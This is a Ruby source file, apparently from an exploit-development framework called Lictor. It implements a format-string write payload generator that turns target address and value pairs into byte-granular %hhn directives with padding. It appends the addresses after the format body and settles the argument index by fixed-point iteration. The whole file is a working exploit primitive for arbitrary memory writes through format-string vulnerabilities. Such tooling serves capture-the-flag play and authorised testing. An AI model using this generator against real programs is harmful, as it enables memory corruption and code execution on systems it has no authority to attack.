# frozen_string_literal: true

module Lictor
  class FmtWriteError < StandardError; end

  # The format-string WRITE engine. The leak stage (fmtstr_leak) has an
  # honest static shape - it is in build_layouts.yml. The write stage
  # does NOT: a %n write has no static byte layout, it is GENERATED from
  # (address, value) pairs the leak+arithmetic produced at runtime. This
  # is why there is deliberately no `fmtstr_write` layout (the removed
  # alias): the write is code that runs over the facts, not a data file.
  #
  # The generalization of the strike builder: give it the writes it must
  # land and the format argument index of the input buffer (fact
  # fmt_offset), and it emits the format string that performs them,
  # byte-granular via %hhn (the most badchar-tolerant: one byte per
  # directive, counts stay small).
  #
  # The target addresses ride AFTER the format body, 8-byte aligned, so
  # the %N$hhn directives index them as stack arguments. The trailing
  # alignment padding is printed after every write, so it never perturbs
  # a written value. The argument index of the addresses depends on the
  # format body length, which depends on the indices: a short fixed-point
  # iteration (converges in one or two rounds) settles it.
  module FmtWrite
    module_function

    # @param writes [Array<Array(Integer, Integer, Integer)>] each
    #   [addr, value, nbytes]; nbytes defaults to the pointer width
    # @param arg_index [Integer] the format arg index of the input
    #   buffer (fact fmt_offset)
    # @param written [Integer] bytes already emitted before this format
    # @param pointer_bytes [Integer] 8 on x64, 4 on x86
    # @return [String] the format string (bytes), no NUL by construction
    def generate(writes:, arg_index:, written: 0, pointer_bytes: 8)
      parts = generate_parts(writes: writes, arg_index: arg_index, written: written,
        pointer_bytes: pointer_bytes)
      (parts[:format] + parts[:addresses]).b
    end

    # The same payload, split into its parts (for inspection/testing):
    #   format    - the directive body (NUL-free, 8-aligned)
    #   addresses - the target addresses, one pointer each, appended
    #   arg0      - the format arg index of the FIRST appended address
    def generate_parts(writes:, arg_index:, written: 0, pointer_bytes: 8)
      raise FmtWriteError, "no writes to perform" if writes.nil? || writes.empty?

      units = expand(writes, pointer_bytes)
      # the addresses carry NUL bytes (high-order zeros of a stack/libc
      # pointer); they MUST ride last, after the whole format body, or
      # the first NUL would truncate the format itself.
      slots = units.size # first guess: body fits in <= units pointer slots
      body = nil
      addr_slot0 = nil
      8.times do
        addr_slot0 = arg_index + slots
        body = build_body(units, addr_slot0, written)
        pad = (-body.bytesize) % pointer_bytes
        total_slots = (body.bytesize + pad) / pointer_bytes
        if total_slots == slots
          body += ("a" * pad)
          break
        end
        slots = total_slots
      end
      raise FmtWriteError, "the format argument index did not converge" unless body

      addresses = units.map { |u| Bytes.word(u[:addr], (pointer_bytes == 8) ? "Q<" : "L<") }.join
      {format: body.b, addresses: addresses.b, arg0: addr_slot0}
    end

    # One %hhn directive writes one byte. Expand each write into its
    # per-byte units, in ascending VALUE order so the running %c count
    # only grows (a decreasing count would need a 256 wrap).
    def expand(writes, pointer_bytes)
      units = []
      writes.each do |addr, value, nbytes|
        nbytes ||= pointer_bytes
        nbytes.times do |i|
          units << {addr: addr + i, byte: (value >> (8 * i)) & 0xff}
        end
      end
      units.sort_by { |u| u[:byte] }
    end

    def build_body(units, addr_slot0, written)
      body = +""
      count = written
      units.each_with_index do |u, i|
        delta = (u[:byte] - (count % 256)) % 256
        if delta.positive?
          # %Nc pads the next conversion to N chars: it bumps the count
          body << "%#{delta}c"
          count += delta
        end
        # %<arg>$hhn writes the low byte of the running count to *arg
        body << "%#{addr_slot0 + i}$hhn"
      end
      body
    end
  end
end
